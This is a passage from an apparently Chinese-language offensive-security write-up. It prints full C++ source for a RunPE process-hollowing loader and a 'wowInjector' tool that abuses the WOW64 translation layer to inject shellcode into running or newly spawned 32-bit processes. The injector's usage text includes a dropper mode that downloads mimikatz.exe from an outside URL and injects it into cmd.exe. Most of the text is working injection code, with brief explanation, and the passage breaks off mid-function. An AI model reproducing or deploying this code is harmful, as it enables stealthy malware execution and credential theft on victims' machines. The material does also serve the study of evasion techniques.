    if (NtHeader->Signature == IMAGE_NT_SIGNATURE) {// Check if image is a PE File.
        ZeroMemory(&PI, sizeof(PI)); // Null the memory
        ZeroMemory(&SI, sizeof(SI)); // Null the memory
        if (CreateProcessA(CurrentFilePath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &SI, &PI)) {
            // Allocate memory for the context.
            CTX = LPCONTEXT(VirtualAlloc(NULL, sizeof(CTX), MEM_COMMIT, PAGE_READWRITE));
            CTX->ContextFlags = CONTEXT_FULL; // Context is allocated
            if (GetThreadContext(PI.hThread, LPCONTEXT(CTX))) {//if context is in thread
                pImageBase = VirtualAllocEx(PI.hProcess, LPVOID(NtHeader->OptionalHeader.ImageBase), NtHeader->OptionalHeader.SizeOfImage, 0x3000, PAGE_EXECUTE_READWRITE);
                if (pImageBase == 0) {
                    NtAPI("ZwTerminateProcess", PI.hProcess, 0);
                    return 0;
                }
                // Write the image to the process
                NtAPI("NtWriteVirtualMemory", PI.hProcess, pImageBase, Image, NtHeader->OptionalHeader.SizeOfHeaders, NULL);
                for (count = 0; count < NtHeader->FileHeader.NumberOfSections; count++) {
                    SectionHeader = PIMAGE_SECTION_HEADER(DWORD(Image) + DOSHeader->e_lfanew + 248 + (count * 40));
                    NtAPI("NtWriteVirtualMemory", PI.hProcess, LPVOID(DWORD(pImageBase) + SectionHeader->VirtualAddress), LPVOID(DWORD(Image) + SectionHeader->PointerToRawData), SectionHeader->SizeOfRawData, 0);
                }
                NtAPI("NtWriteVirtualMemory", PI.hProcess, LPVOID(CTX->Ebx + 8), PVOID(&NtHeader->OptionalHeader.ImageBase), 4, 0);
                // Move address of entry point to the eax register
                CTX->Eax = DWORD(pImageBase) + NtHeader->OptionalHeader.AddressOfEntryPoint;
                NtAPI("NtSetContextThread", PI.hThread, CTX); // Set the context
                DWORD useless;
                NtAPI("NtResumeThread", PI.hThread, &useless); //´Start the process/call main()
                return 0; // Operation was successful.
            }
        }
    }
}
```

完整项目代码：

```c++
//wowGrail.cpp
//   Compile It in Release mode, if you're using MSVC toolchain. due to MSVC's performance instrumentation in Debug mode, there'll be an unexpected memory layout.
#include <iostream>
#include <intrin.h>
#include <Windows.h>
#include "wow64ext.h"
#pragma warning(disable:4996)
using namespace std;
auto memcpy64 = ((void(cdecl*)(ULONG64, ULONG64, ULONG64))((PCSTR)
    // enter 64 bit mode 切换至64位模式
    "\x6a\x33\xe8\x00\x00\x00\x00\x83\x04\x24\x05\xcb"
    // memcpy for 64 bit 读取起点RSI 写入起点RDI 拷贝用rep movs [rdi],[rsi]
    "\x67\x48\x8b\x7c\x24\x04\x67\x48\x8b\x74\x24\x0c\x67\x48\x8b\x4c\x24\x14\xf3\xa4"
    // exit 64 bit mode 切换回64位模式
    "\xe8\x00\x00\x00\x00\xc7\x44\x24\x04\x23\x00\x00\x00\x83\x04\x24\x0d\xcb\xc3"
));
PEB64* getPtr_Peb64() { //泄露当前WOW64进程中64位PEB环境资讯块位址
    return ((PEB64 * (*)()) & "\x65\xA1\x60\x00\x00\x00\xC3")(); // mov eax,gs:[00000060]; ret
}
string get64b_CSTR(ULONG64 ptr64bStr) { //将4GB位址以上的字符数组字符串或宽字符数组字符串拷贝到32位变数中 以string资料结构储存
    CHAR szBuf[MAX_PATH];
    memcpy64((ULONG64)&szBuf, ptr64bStr, sizeof(szBuf));
    return *new string(szBuf);
}
wstring get64b_WSTR(ULONG64 ptr64bStr) { //将4GB位址以上的字符数组字符串或宽字符数组字符串拷贝到32位变数中 以wstring资料结构储存
    WCHAR szBuf[MAX_PATH];
    memcpy64((ULONG64)&szBuf, ptr64bStr, sizeof(szBuf));
    return *new wstring(szBuf);
}
UINT64 getPtr_Module64(const wchar_t* szDllName) { //泄露任意指定名称的64位DLL映像基址
    PEB_LDR_DATA64 ldrNode = {};
    LDR_DATA_TABLE_ENTRY64 currNode = {};
    memcpy64((ULONG64)&ldrNode, (ULONG64)getPtr_Peb64()->Ldr, sizeof(ldrNode));/ / fetch ldr head node
    for (ULONG64 ptrCurr = ldrNode.InLoadOrderModuleList.Flink;; ptrCurr = currNode.InLoadOrderLinks.Flink) { // read the first ldr node (should be the current EXE module)
        memcpy64((ULONG64)&currNode, ptrCurr, sizeof(currNode));
        if (wcsstr(szDllName, get64b_WSTR(currNode.BaseDllName.Buffer).c_str()))
            return currNode.DllBase;
    }
    return 0;
}
void getPtr_Wow64SystemServiceEx(UINT64 &value) {
    auto ptr_wow64Mod = getPtr_Module64(L"wow64.dll");
    printf("[v] current wow64.dll @ %llx\n", ptr_wow64Mod);
    char exeBuf[4096];
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod, sizeof(exeBuf));
    auto k = PIMAGE_NT_HEADERS64(&exeBuf[0] + PIMAGE_DOS_HEADER(exeBuf)->e_lfanew);
    auto rvaExportTable = k->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod + rvaExportTable, sizeof(exeBuf));
    auto numOfNames = PIMAGE_EXPORT_DIRECTORY(exeBuf)->NumberOfNames;
    auto arrOfNames = new UINT32[numOfNames + 1], arrOfFuncs = new UINT32[numOfNames + 1];
    auto addrOfNameOrds = new UINT16[numOfNames + 1];
    memcpy64((ULONG)arrOfNames, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNames, sizeof(UINT32) * numOfNames);
    memcpy64((ULONG)addrOfNameOrds, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNameOrdinals, sizeof(UINT16) * numOfNames);
    memcpy64((ULONG)arrOfFuncs, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfFunctions, sizeof(UINT32) * numOfNames);
    for (size_t i = 0; i < numOfNames; i++) {
        auto currApiName = get64b_CSTR(ptr_wow64Mod + arrOfNames[i]);
        printf("[v] found export API -- %s\n", currApiName.c_str());
        if (strstr("Wow64SystemServiceEx", currApiName.c_str()))
            value = ptr_wow64Mod + arrOfFuncs[addrOfNameOrds[i]];
    }
}
size_t getBytecodeOfNtAPI(const char* ntAPItoLookup) {
    static BYTE* dumpImage = 0;
    if (dumpImage == nullptr) {
        FILE* fileptr; BYTE* buffer; LONGLONG filelen; // read whole PE static binary.
        fileptr = fopen("C:/Windows/SysWoW64/ntdll.dll", "rb");
        fseek(fileptr, 0, SEEK_END);
        filelen = ftell(fileptr);
        rewind(fileptr);
        buffer = (BYTE*)malloc((filelen + 1) * sizeof(char));
        fread(buffer, filelen, 1, fileptr);
        PIMAGE_NT_HEADERS ntHdr = (IMAGE_NT_HEADERS*)(buffer + ((IMAGE_DOS_HEADER*)buffer)->e_lfanew); // dump static PE binary into image
        dumpImage = (BYTE*)malloc(ntHdr->OptionalHeader.SizeOfImage);
        memcpy(dumpImage, buffer, ntHdr->OptionalHeader.SizeOfHeaders);
        for (size_t i = 0; i < ntHdr->FileHeader.NumberOfSections; i++) {
            auto curr = PIMAGE_SECTION_HEADER(size_t(ntHdr) + sizeof(IMAGE_NT_HEADERS))[i];
            memcpy(dumpImage + curr.VirtualAddress, buffer + curr.PointerToRawData, curr.SizeOfRawData);
        }
        free(buffer);
        fclose(fileptr);
    }
    PIMAGE_NT_HEADERS ntHdr = (IMAGE_NT_HEADERS*)(dumpImage + ((IMAGE_DOS_HEADER*)dumpImage)->e_lfanew); // EAT parse.
    auto a = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY ied = (PIMAGE_EXPORT_DIRECTORY)((LPBYTE)dumpImage + a.VirtualAddress);
    uint32_t* addrOfNames = (uint32_t*)((size_t)dumpImage + ied->AddressOfNames);
    uint16_t* addrOfNameOrds = (uint16_t*)((size_t)dumpImage + ied->AddressOfNameOrdinals);
    uint32_t* AddrOfFuncAddrs = (uint32_t*)((size_t)dumpImage + ied->AddressOfFunctions);
    if (ied->NumberOfNames == 0) return (size_t)0;
    for (DWORD i = 0; i < ied->NumberOfNames; i++)
        if (!stricmp((char*)((size_t)dumpImage + addrOfNames[i]), ntAPItoLookup))
            return ((size_t)dumpImage + AddrOfFuncAddrs[addrOfNameOrds[i]]);
    return 0;
}
#include <stdarg.h>
#include <stdio.h>
int NtAPI(const char* szNtApiToCall, ...) {
    PCHAR jit_stub;
    PCHAR apiAddr = PCHAR(getBytecodeOfNtAPI(szNtApiToCall));
    static uint64_t ptrTranslator(0);
    if (!ptrTranslator) getPtr_Wow64SystemServiceEx(ptrTranslator);
    static uint8_t stub_template[] = {
        /* +00 - mov eax, 00000000      */ 0xB8, 0x00, 0x00, 0x00, 0x00,
        /* +05 - mov edx, ds:[esp+0x4]  */ 0x8b, 0x54, 0x24, 0x04,
        /* +09 - mov    ecx,eax         */ 0x89, 0xC1,
        /* +0B - enter 64 bit mode      */ 0x6A, 0x33, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x83, 0x04, 0x24, 0x05, 0xCB,
        /* +17 - xchg r14, rsp */        0x49, 0x87, 0xE6,
        /* +1A - call qword ptr [DEADBEEF] */ 0xFF, 0x14, 0x25, 0xEF, 0xBE, 0xAD, 0xDE,
        /* +21 - xchg r14, rsp */ 0x49, 0x87, 0xE6,
        /* +24 - exit 64 bit mode  */ 0xE8, 0x0, 0x0, 0, 0, 0xC7,0x44, 0x24, 4, 0x23, 0, 0, 0, 0x83, 4, 0x24, 0xD, 0xCB,
        0xc3,
    };
    jit_stub = (PCHAR)VirtualAlloc(0, sizeof(stub_template), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(jit_stub, stub_template, sizeof(stub_template));
    va_list    args;
    va_start(args, szNtApiToCall);
    *((uint32_t*)&jit_stub[0x01]) = *(uint32_t*)&apiAddr[1];
    *((uint32_t*)&jit_stub[0x1d]) = (size_t)&ptrTranslator;
    auto ret = ((NTSTATUS(__cdecl*)(...))jit_stub)(args);
    return ret;
}
int RunPortableExecutable(void* Image) {
    IMAGE_DOS_HEADER* DOSHeader; // For Nt DOS Header symbols
    IMAGE_NT_HEADERS* NtHeader; // For Nt PE Header objects & symbols
    IMAGE_SECTION_HEADER* SectionHeader;
    PROCESS_INFORMATION PI;
    STARTUPINFOA SI;
    CONTEXT* CTX;
    DWORD* ImageBase; //Base address of the image
    void* pImageBase; // Pointer to the image base
    int count;
    char CurrentFilePath[1024] = "C:\\Windows\\SysWOW64\\calc.exe";
    DOSHeader = PIMAGE_DOS_HEADER(Image); // Initialize Variable
    NtHeader = PIMAGE_NT_HEADERS(DWORD(Image) + DOSHeader->e_lfanew); // Initialize
    if (NtHeader->Signature == IMAGE_NT_SIGNATURE) {// Check if image is a PE File.
        ZeroMemory(&PI, sizeof(PI)); // Null the memory
        ZeroMemory(&SI, sizeof(SI)); // Null the memory
        if (CreateProcessA(CurrentFilePath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &SI, &PI)) {
            CTX = LPCONTEXT(VirtualAlloc(NULL, sizeof(CTX), MEM_COMMIT, PAGE_READWRITE));// Allocate memory for the context.
            CTX->ContextFlags = CONTEXT_FULL; // Context is allocated
            if (GetThreadContext(PI.hThread, LPCONTEXT(CTX))) {//if context is in thread
                pImageBase = VirtualAllocEx(PI.hProcess, LPVOID(NtHeader->OptionalHeader.ImageBase), NtHeader->OptionalHeader.SizeOfImage, 0x3000, PAGE_EXECUTE_READWRITE);
                if (pImageBase == 0) {
                    NtAPI("ZwTerminateProcess", PI.hProcess, 0);
                    return 0;
                }
                NtAPI("NtWriteVirtualMemory", PI.hProcess, pImageBase, Image, NtHeader->OptionalHeader.SizeOfHeaders, NULL); // Write the image to the process
                for (count = 0; count < NtHeader->FileHeader.NumberOfSections; count++) {
                    SectionHeader = PIMAGE_SECTION_HEADER(DWORD(Image) + DOSHeader->e_lfanew + 248 + (count * 40));
                    NtAPI("NtWriteVirtualMemory", PI.hProcess, LPVOID(DWORD(pImageBase) + SectionHeader->VirtualAddress), LPVOID(DWORD(Image) + SectionHeader->PointerToRawData), SectionHeader->SizeOfRawData, 0);
                }
                NtAPI("NtWriteVirtualMemory", PI.hProcess, LPVOID(CTX->Ebx + 8), PVOID(&NtHeader->OptionalHeader.ImageBase), 4, 0);
                CTX->Eax = DWORD(pImageBase) + NtHeader->OptionalHeader.AddressOfEntryPoint; // Move address of entry point to the eax register
                NtAPI("NtSetContextThread", PI.hThread, CTX); // Set the context
                DWORD useless;
                NtAPI("NtResumeThread", PI.hThread, &useless); //´Start the process/call main()
                return 0; // Operation was successful.
            }
        }
    }
}
#pragma warning(disable:4996)
BYTE* MapFileToMemory(const char filename[]) {
    FILE *fileptr;
    BYTE *buffer;
    fileptr = fopen(filename, "rb");  // Open the file in binary mode
    fseek(fileptr, 0, SEEK_END);          // Jump to the end of the file
    long filelen = ftell(fileptr);             // Get the current byte offset in the file
    rewind(fileptr);                      // Jump back to the beginning of the file
    buffer = (BYTE *)malloc((filelen + 1) * sizeof(char)); // Enough memory for file + \0
    fread(buffer, filelen, 1, fileptr); // Read in the entire file
    fclose(fileptr); // Close the file
    return buffer;
}
int main(void) {
    RunPortableExecutable(MapFileToMemory("C:/toolchain/picaball.exe")); // hey, RunPE again: github.com/Zer0Mem0ry/RunPE
    return 0;
};

//wow64ext.h
#pragma once
#include <windows.h>
#ifndef STATUS_SUCCESS
    #define STATUS_SUCCESS 0
#endif
#pragma pack(push)
#pragma pack(1)
template <class T>
struct _LIST_ENTRY_T{
    T Flink;
    T Blink;
};
template <class T>
struct _UNICODE_STRING_T{
    union{
        struct{
            WORD Length;
            WORD MaximumLength;
        };
        T dummy;
    };
    T Buffer;
};
template <class T>
struct _NT_TIB_T{
    T ExceptionList;
    T StackBase;
    T StackLimit;
    T SubSystemTib;
    T FiberData;
    T ArbitraryUserPointer;
    T Self;
};
template <class T>
struct _CLIENT_ID{
    T UniqueProcess;
    T UniqueThread;
};
template <class T>
struct _TEB_T_{
    _NT_TIB_T<T> NtTib;
    T EnvironmentPointer;
    _CLIENT_ID<T> ClientId;
    T ActiveRpcHandle;
    T ThreadLocalStoragePointer;
    T ProcessEnvironmentBlock;
    DWORD LastErrorValue;
    DWORD CountOfOwnedCriticalSections;
    T CsrClientThread;
    T Win32ThreadInfo;
    DWORD User32Reserved[26];
    //rest of the structure is not defined for now, as it is not needed
};
template <class T>
struct _LDR_DATA_TABLE_ENTRY_T{
    _LIST_ENTRY_T<T> InLoadOrderLinks;
    _LIST_ENTRY_T<T> InMemoryOrderLinks;
    _LIST_ENTRY_T<T> InInitializationOrderLinks;
    T DllBase;
    T EntryPoint;
    union{
        DWORD SizeOfImage;
        T dummy01;
    };
    _UNICODE_STRING_T<T> FullDllName;
    _UNICODE_STRING_T<T> BaseDllName;
    DWORD Flags;
    WORD LoadCount;
    WORD TlsIndex;
    union{
        _LIST_ENTRY_T<T> HashLinks;
        struct {
            T SectionPointer;
            T CheckSum;
        };
    };
    union{
        T LoadedImports;
        DWORD TimeDateStamp;
    };
    T EntryPointActivationContext;
    T PatchInformation;
    _LIST_ENTRY_T<T> ForwarderLinks;
    _LIST_ENTRY_T<T> ServiceTagLinks;
    _LIST_ENTRY_T<T> StaticLinks;
    T ContextInformation;
    T OriginalBase;
    _LARGE_INTEGER LoadTime;
};
template <class T>
struct _PEB_LDR_DATA_T{
    DWORD Length;
    DWORD Initialized;
    T SsHandle;
    _LIST_ENTRY_T<T> InLoadOrderModuleList;
    _LIST_ENTRY_T<T> InMemoryOrderModuleList;
    _LIST_ENTRY_T<T> InInitializationOrderModuleList;
    T EntryInProgress;
    DWORD ShutdownInProgress;
    T ShutdownThreadId;

};
template <class T, class NGF, int A>
struct _PEB_T{
    union{
        struct{
            BYTE InheritedAddressSpace;
            BYTE ReadImageFileExecOptions;
            BYTE BeingDebugged;
            BYTE BitField;
        };
        T dummy01;
    };
    T Mutant;
    T ImageBaseAddress;
    T Ldr;
    T ProcessParameters;
    T SubSystemData;
    T ProcessHeap;
    T FastPebLock;
    T AtlThunkSListPtr;
    T IFEOKey;
    T CrossProcessFlags;
    T UserSharedInfoPtr;
    DWORD SystemReserved;
    DWORD AtlThunkSListPtr32;
    T ApiSetMap;
    T TlsExpansionCounter;
    T TlsBitmap;
    DWORD TlsBitmapBits[2];
    T ReadOnlySharedMemoryBase;
    T HotpatchInformation;
    T ReadOnlyStaticServerData;
    T AnsiCodePageData;
    T OemCodePageData;
    T UnicodeCaseTableData;
    DWORD NumberOfProcessors;
    union{
        DWORD NtGlobalFlag;
        NGF dummy02;
    };
    LARGE_INTEGER CriticalSectionTimeout;
    T HeapSegmentReserve;
    T HeapSegmentCommit;
    T HeapDeCommitTotalFreeThreshold;
    T HeapDeCommitFreeBlockThreshold;
    DWORD NumberOfHeaps;
    DWORD MaximumNumberOfHeaps;
    T ProcessHeaps;
    T GdiSharedHandleTable;
    T ProcessStarterHelper;
    T GdiDCAttributeList;
    T LoaderLock;
    DWORD OSMajorVersion;
    DWORD OSMinorVersion;
    WORD OSBuildNumber;
    WORD OSCSDVersion;
    DWORD OSPlatformId;
    DWORD ImageSubsystem;
    DWORD ImageSubsystemMajorVersion;
    T ImageSubsystemMinorVersion;
    T ActiveProcessAffinityMask;
    T GdiHandleBuffer[A];
    T PostProcessInitRoutine;
    T TlsExpansionBitmap;
    DWORD TlsExpansionBitmapBits[32];
    T SessionId;
    ULARGE_INTEGER AppCompatFlags;
    ULARGE_INTEGER AppCompatFlagsUser;
    T pShimData;
    T AppCompatInfo;
    _UNICODE_STRING_T<T> CSDVersion;
    T ActivationContextData;
    T ProcessAssemblyStorageMap;
    T SystemDefaultActivationContextData;
    T SystemAssemblyStorageMap;
    T MinimumStackCommit;
    T FlsCallback;
    _LIST_ENTRY_T<T> FlsListHead;
    T FlsBitmap;
    DWORD FlsBitmapBits[4];
    T FlsHighIndex;
    T WerRegistrationData;
    T WerShipAssertPtr;
    T pContextData;
    T pImageHeaderHash;
    T TracingFlags;
};
typedef _LDR_DATA_TABLE_ENTRY_T<DWORD> LDR_DATA_TABLE_ENTRY32;
typedef _LDR_DATA_TABLE_ENTRY_T<DWORD64> LDR_DATA_TABLE_ENTRY64;
typedef _TEB_T_<DWORD> TEB32;
typedef _TEB_T_<DWORD64> TEB64;
typedef _PEB_LDR_DATA_T<DWORD> PEB_LDR_DATA32;
typedef _PEB_LDR_DATA_T<DWORD64> PEB_LDR_DATA64;
typedef _PEB_T<DWORD, DWORD64, 34> PEB32;
typedef _PEB_T<DWORD64, DWORD, 30> PEB64;
struct _XSAVE_FORMAT64{
    WORD ControlWord;
    WORD StatusWord;
    BYTE TagWord;
    BYTE Reserved1;
    WORD ErrorOpcode;
    DWORD ErrorOffset;
    WORD ErrorSelector;
    WORD Reserved2;
    DWORD DataOffset;
    WORD DataSelector;
    WORD Reserved3;
    DWORD MxCsr;
    DWORD MxCsr_Mask;
    _M128A FloatRegisters[8];
    _M128A XmmRegisters[16];
    BYTE Reserved4[96];
};
struct _CONTEXT64{
    DWORD64 P1Home;
    DWORD64 P2Home;
    DWORD64 P3Home;
    DWORD64 P4Home;
    DWORD64 P5Home;
    DWORD64 P6Home;
    DWORD ContextFlags;
    DWORD MxCsr;
    WORD SegCs;
    WORD SegDs;
    WORD SegEs;
    WORD SegFs;
    WORD SegGs;
    WORD SegSs;
    DWORD EFlags;
    DWORD64 Dr0;
    DWORD64 Dr1;
    DWORD64 Dr2;
    DWORD64 Dr3;
    DWORD64 Dr6;
    DWORD64 Dr7;
    DWORD64 Rax;
    DWORD64 Rcx;
    DWORD64 Rdx;
    DWORD64 Rbx;
    DWORD64 Rsp;
    DWORD64 Rbp;
    DWORD64 Rsi;
    DWORD64 Rdi;
    DWORD64 R8;
    DWORD64 R9;
    DWORD64 R10;
    DWORD64 R11;
    DWORD64 R12;
    DWORD64 R13;
    DWORD64 R14;
    DWORD64 R15;
    DWORD64 Rip;
    _XSAVE_FORMAT64 FltSave;
    _M128A Header[2];
    _M128A Legacy[8];
    _M128A Xmm0;
    _M128A Xmm1;
    _M128A Xmm2;
    _M128A Xmm3;
    _M128A Xmm4;
    _M128A Xmm5;
    _M128A Xmm6;
    _M128A Xmm7;
    _M128A Xmm8;
    _M128A Xmm9;
    _M128A Xmm10;
    _M128A Xmm11;
    _M128A Xmm12;
    _M128A Xmm13;
    _M128A Xmm14;
    _M128A Xmm15;
    _M128A VectorRegister[26];
    DWORD64 VectorControl;
    DWORD64 DebugControl;
    DWORD64 LastBranchToRip;
    DWORD64 LastBranchFromRip;
    DWORD64 LastExceptionToRip;
    DWORD64 LastExceptionFromRip;
};
// Below defines for .ContextFlags field are taken from WinNT.h
#ifndef CONTEXT_AMD64
#define CONTEXT_AMD64 0x100000
#endif
#define CONTEXT64_CONTROL (CONTEXT_AMD64 | 0x1L)
#define CONTEXT64_INTEGER (CONTEXT_AMD64 | 0x2L)
#define CONTEXT64_SEGMENTS (CONTEXT_AMD64 | 0x4L)
#define CONTEXT64_FLOATING_POINT  (CONTEXT_AMD64 | 0x8L)
#define CONTEXT64_DEBUG_REGISTERS (CONTEXT_AMD64 | 0x10L)
#define CONTEXT64_FULL (CONTEXT64_CONTROL | CONTEXT64_INTEGER | CONTEXT64_FLOATING_POINT)
#define CONTEXT64_ALL (CONTEXT64_CONTROL | CONTEXT64_INTEGER | CONTEXT64_SEGMENTS | CONTEXT64_FLOATING_POINT | CONTEXT64_DEBUG_REGISTERS)
#define CONTEXT64_XSTATE (CONTEXT_AMD64 | 0x20L)
#pragma pack(pop)
#ifdef WOW64EXT_EXPORTS
    #define SPEC dllexport
#else
    #define SPEC dllimport
#endif
extern "C"{
    __declspec(SPEC)DWORD64 __cdecl X64Call(DWORD64 func, int argC, ...);
    __declspec(SPEC)DWORD64 __cdecl GetModuleHandle64(wchar_t* lpModuleName);
    __declspec(SPEC)DWORD64 __cdecl GetProcAddress64(DWORD64 hModule, char* funcName);
    __declspec(SPEC)SIZE_T __cdecl VirtualQueryEx64(HANDLE hProcess, DWORD64 lpAddress, MEMORY_BASIC_INFORMATION64* lpBuffer, SIZE_T dwLength);
    __declspec(SPEC)DWORD64 __cdecl VirtualAllocEx64(HANDLE hProcess, DWORD64 lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect);
    __declspec(SPEC)BOOL __cdecl VirtualFreeEx64(HANDLE hProcess, DWORD64 lpAddress, SIZE_T dwSize, DWORD dwFreeType);
    __declspec(SPEC)BOOL __cdecl VirtualProtectEx64(HANDLE hProcess, DWORD64 lpAddress, SIZE_T dwSize, DWORD flNewProtect, DWORD* lpflOldProtect);
    __declspec(SPEC)BOOL __cdecl ReadProcessMemory64(HANDLE hProcess, DWORD64 lpBaseAddress, LPVOID lpBuffer, SIZE_T nSize, SIZE_T *lpNumberOfBytesRead);
    __declspec(SPEC)BOOL __cdecl WriteProcessMemory64(HANDLE hProcess, DWORD64 lpBaseAddress, LPVOID lpBuffer, SIZE_T nSize, SIZE_T *lpNumberOfBytesWritten);
    __declspec(SPEC)BOOL __cdecl GetThreadContext64(HANDLE hThread, _CONTEXT64* lpContext);
    __declspec(SPEC)BOOL __cdecl SetThreadContext64(HANDLE hThread, _CONTEXT64* lpContext);
    __declspec(SPEC)VOID __cdecl SetLastErrorFromX64Call(DWORD64 status);
}
```

### 天堂注入器

每次进出WOW64层必须先备份当下32位运行状态，模拟盖茨系统中断，再接着从32位运行状态备份快照还原。如果能泄露任意WOW64进程该备份快照储存地址，并修改快照中32位执行绪返回地址，就可控制该32位程式离开WOW64翻译层后要执行去哪里。原理参考WOW64模拟机初始化函数`RunSimulatedCode`函数入口程式码。

无论TEB32/64或PEB32/64其实再系统记忆分配上是申请一大块记忆体，才接着将其拆解为上述四块资料结构。Windows内核在生成任何用户模式新进程时，用`nt!MiCreatePebOrTeb`来替新进程创建TEB与PEB结构使用的记忆体，原生和WOW64进程皆如此。正常情况下内核开一块2000h的记忆体足够了，WOW64进程需要开3000h，再拆为4块资料结构使用。在实际WOW64进程孵化阶段，系统先正确填好WOW64进程64位PEB结构，再接着将64位PEB结构咨询拷贝至32位PEB结构中。

也就是说，只要能泄露任何一块资料结构地址，便能得知其余三块所有地址。例如将Mimikatz注入32位CMD命令中断cmd.exe中执行：

```c++
uint32_t getShadowContext32(HANDLE hProcess, uint32_t PEB) { //通过任何一块已知资料结构来泄露其余三块资料结构 传入WOW64进程当前已知的PEB32地址
    uint32_t teb32 = PEB + 0x3000, teb64 = teb32 - 0x2000, ptrCtx = 0;
    ReadProcessMemory(hProcess, (LPCVOID)(teb64 + 0x1488), &ptrCtx, sizeof(ptrCtx), 0); //取出当前WOW64进程32位执行绪快取结构上下文地址
    return ptrCtx + 4;
}
void hollowing(const PWSTR path, const BYTE* shellcode, DWORD shellcodeSize) { //劫持快取
    wchar_t pathRes[MAX_PATH] = { 0 };
    PROCESS_INFORMATION PI = { 0 };
    STARTUPINFOW SI = { 0 };
    CONTEXT CTX = { 0 };
    memcpy(pathRes, path, sizeof(pathRes));
    CreateProcessW(pathRes, NULL, NULL, NULL, FALSE, BELOW_NORMAL_PRIORITY_CLASS, NULL, NULL, &SI, &PI);
    size_t shellcodeAddr = (size_t)VirtualAllocEx(PI.hProcess, 0, shellcodeSize, 0x3000, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(PI.hProcess, (void*)shellcodeAddr, shellcode, shellcodeSize, 0);
    CTX.ContextFlags = CONTEXT_FULL;
    GetThreadContext(PI.hThread, (&CTX));
    uint32_t remoteContext = getShadowContext32(PI.hProcess, CTX.Ebx);
    WriteProcessMemory(PI.hProcess, LPVOID(remoteContext + offsetof(CONTEXT, Eip)), LPVOID(&shellcodeAddr), 4, 0);
    WaitForSingleObject(PI.hProcess, INFINITE);
}
```

完整源码：

```c++
//wowInjector.cpp
#include <stdio.h>
#include <vector>
#include <windows.h>
using namespace std;
#pragma warning(disable:4996)
#include "peb.h"
#include "shellcodify.h"
#include "http_download.h"
bool readBinFile(const wchar_t fileName[], char** bufPtr, DWORD& length) {
    if (FILE* fp = _wfopen(fileName, L"rb")) {
        fseek(fp, 0, SEEK_END);
        length = ftell(fp);
        *bufPtr = new char[length + 1];
        fseek(fp, 0, SEEK_SET);
        fread(*bufPtr, sizeof(char), length, fp);
        return true;
    }
    return false;
}
uint32_t getShadowContext32(HANDLE hProcess, uint32_t PEB) {
    uint32_t teb32 = PEB + 0x3000, teb64 = teb32 - 0x2000, ptrCtx = 0;
    ReadProcessMemory(hProcess, (LPCVOID)(teb64 + 0x1488), &ptrCtx, sizeof(ptrCtx), 0);
    return ptrCtx + 4;
}
void hollowing(const PWSTR path, const BYTE* shellcode, DWORD shellcodeSize) {
    wchar_t pathRes[MAX_PATH] = { 0 };
    PROCESS_INFORMATION PI = { 0 };
    STARTUPINFOW SI = { 0 };
    CONTEXT CTX = { 0 };
    memcpy(pathRes, path, sizeof(pathRes));
    CreateProcessW(pathRes, NULL, NULL, NULL, FALSE, BELOW_NORMAL_PRIORITY_CLASS, NULL, NULL, &SI, &PI);
    size_t shellcodeAddr = (size_t)VirtualAllocEx(PI.hProcess, 0, shellcodeSize, 0x3000, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(PI.hProcess, (void*)shellcodeAddr, shellcode, shellcodeSize, 0);
    CTX.ContextFlags = CONTEXT_FULL;
    GetThreadContext(PI.hThread, (&CTX));
    uint32_t remoteContext = getShadowContext32(PI.hProcess, CTX.Ebx);
    WriteProcessMemory(PI.hProcess, LPVOID(remoteContext + offsetof(CONTEXT, Eip)), LPVOID(&shellcodeAddr), 4, 0);
    WaitForSingleObject(PI.hProcess, INFINITE);
}
void inject(WORD pid, const BYTE* shellcode, DWORD shellcodeSize) {
    auto hProc = OpenProcess(PROCESS_ALL_ACCESS, TRUE, pid);
    size_t shellcodeAddr = (size_t)VirtualAllocEx(hProc, 0, shellcodeSize, 0x3000, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(hProc, (void*)shellcodeAddr, shellcode, shellcodeSize, 0);
    wprintf(L"[+] shellcode current at %x\n", shellcodeAddr);
    auto peb = (PROCESS_BASIC_INFORMATION*)QueryProcessInformation(hProc, 0, sizeof(PROCESS_BASIC_INFORMATION));
    auto k = getShadowContext32(hProc, (uint32_t)peb->PebBaseAddress) + offsetof(CONTEXT, Eip);
    WriteProcessMemory(hProc, LPVOID(k), LPVOID(&shellcodeAddr), 4, 0);
}
int wmain(int argc, wchar_t** argv) {
    if (argc < 3) {
        wprintf(L"WOW64 Injector - Abusing WOW64 Layer to Inject, by aaaddress1@chroot.org\n");
        wprintf(L"usage: ./wowInjector [option] [payload] [destination]\n");
        wprintf(L"  -- \n");
        wprintf(L"  ex#1 ./wowInjector injection  C:/msgbox.exe [PID]\n");
        wprintf(L"  ex#2 ./wowInjector hollowing  C:/msgbox.exe C:/Windows/SysWOW64/notepad.exe\n");
        wprintf(L"  ex#3 ./wowInjector dropper    http://30cm.tw/mimikatz.exe C:/Windows/SySWOW64/cmd.exe\n");
        wprintf(L"\n");
        return 0;
    }
    bool mode_Dropper = !wcsicmp(argv[1], L"dropper"), mode_Inject = !wcsicmp(argv[1], L"injection"),mode_Hollowing = !wcsicmp(argv[1], L"hollowing");
    PCHAR ptrToExe(0), ptrToShc(0); DWORD lenExe, lenShc;
    if (mode_Inject || mode_Hollowing) {
        wprintf(L"[?] read payload from %s\n", argv[2]);
        if (readBinFile(argv[2], &ptrToExe, lenExe))
            wprintf(L"[v] read sourece exe file ok.\n");
        else
            wprintf(L"[x] fail to read source exe file.\n");
    }
    else if (mode_Dropper) {
        wprintf(L"[?] download payload from %s\n", argv[2]);
        auto binPayload = httpRecv(argv[2]);
